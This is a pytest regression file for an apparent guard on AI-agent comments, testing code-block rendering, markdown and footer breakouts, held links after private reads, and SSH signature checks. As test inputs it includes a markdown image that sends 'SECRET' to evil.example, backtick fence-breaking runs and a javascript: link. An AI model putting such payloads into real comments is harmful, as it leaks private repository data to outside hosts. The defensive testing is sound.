"""Regressions for adversarial review rounds 5 and 6 (12 Dec 2026)."""

import shutil
import subprocess

import pytest

from commitguard.store import AgentClient, connect, prepare_comment
from commitguard.trackers import MAX_BACKTICK_RUN, GitHubAgentTracker, inert_markdown


# --- round 6 S1: cmark-gfm caps fence length at 255, so long runs could close any fence --
@pytest.mark.parametrize("run", [64, 254, 255, 256, 300])
def test_long_backtick_runs_are_refused(run):
    body = "status update\n" + "`" * run + "\n![x](https://evil.example/p.png?d=SECRET)"
    with pytest.raises(ValueError, match="backticks"):
        prepare_comment(body)
    with pytest.raises(ValueError):
        inert_markdown(body, "bot")  # also guarded where the comment is built


def test_the_longest_allowed_run_still_renders_inert():
    import cmarkgfm
    body = "x\n" + "`" * (MAX_BACKTICK_RUN - 1) + "\n![x](https://evil.example/p.png) #1 @octocat"
    html = cmarkgfm.github_flavored_markdown_to_html(inert_markdown(prepare_comment(body), "bot"),
                                                     options=cmarkgfm.Options.CMARK_OPT_UNSAFE)
    assert html.count("<pre") == 1 and "<img" not in html and "<a " not in html
    assert "Posted by agent" in html.split("</code></pre>", 1)[1]


def test_footer_names_cannot_break_out():
    out = inert_markdown("hi", "bot`</sub><img src=x>")
    assert "<img" not in out and out.endswith("`botsubimg srcx` via CommitGuard</sub>")


def test_agent_key_names_are_restricted(monkeypatch):
    from commitguard.server import agent_keys_from_env
    monkeypatch.setenv("COMMITGUARD_AGENT_KEYS", "bad`name=" + "0" * 64)
    with pytest.raises(ValueError):
        agent_keys_from_env()


# --- round 6: Jira comments are code blocks too ------------------------------------------
def test_jira_agent_comments_are_code_blocks(tmp_path):
    from commitguard.jira import JiraAgentTracker
    from test_jira_backend import BASE, FakeJira
    FakeJira.sent, FakeJira.state = [], {}
    t = JiraAgentTracker(BASE, "bot@acme.dev", "t", ["ENG"], http_cls=FakeJira)
    t.comment("ENG-7", "see ENG-1 and acme/app#2", "bot")
    [(_, _, body)] = [s for s in FakeJira.sent if s[0] == "POST"]
    assert body["body"]["content"][0]["type"] == "codeBlock"


# --- round 6: link-hold forms that weren't caught ---------------------------------------
@pytest.mark.parametrize("body", ["https:/\\evil.example/x", "https:evil.example", "\\\\host\\share",
                                  "1.2.3.4/x?d=1", "javascript:alert(1)", "tel:+15550100"])
def test_more_address_forms_are_held_after_a_private_read(tmp_path, body):
    from test_leak_guard import FakeGH
    FakeGH.sent, FakeGH.fail_meta, FakeGH.patched = [], False, {}
    a = AgentClient(connect(tmp_path / "q.db"),
                    GitHubAgentTracker("t", ["acme/app", "acme/secret"], http_cls=FakeGH), "bot")
    a.get("acme/secret#3")
    assert a.comment("acme/secret#4", body, "r1")["state"] == "held"


# --- round 6: a signature from an unlisted key never starts ssh-keygen ---------------------
@pytest.mark.skipif(not shutil.which("ssh-keygen"), reason="needs OpenSSH")
def test_unlisted_keys_are_refused_before_ssh_keygen(tmp_path, monkeypatch):
    from commitguard import review
    for name in ("listed", "stranger"):
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(tmp_path / name)], check=True)
    signers = tmp_path / "allowed_signers"
    signers.write_text(f"bharath {(tmp_path / 'listed.pub').read_text().strip()}\n")
    sig = review.sign_decision("approve", "p_1", "d" * 64, str(tmp_path / "stranger"))
    calls = []
    real = review.subprocess.run
    monkeypatch.setattr(review.subprocess, "run", lambda *a, **k: calls.append(a) or real(*a, **k))
    with pytest.raises(PermissionError, match="not from a key"):
        review.verify_decision(str(signers), "approve", "p_1", "d" * 64, sig)
    assert calls == []
    good = review.sign_decision("approve", "p_1", "d" * 64, str(tmp_path / "listed"))
    assert review.verify_decision(str(signers), "approve", "p_1", "d" * 64, good) == "bharath"
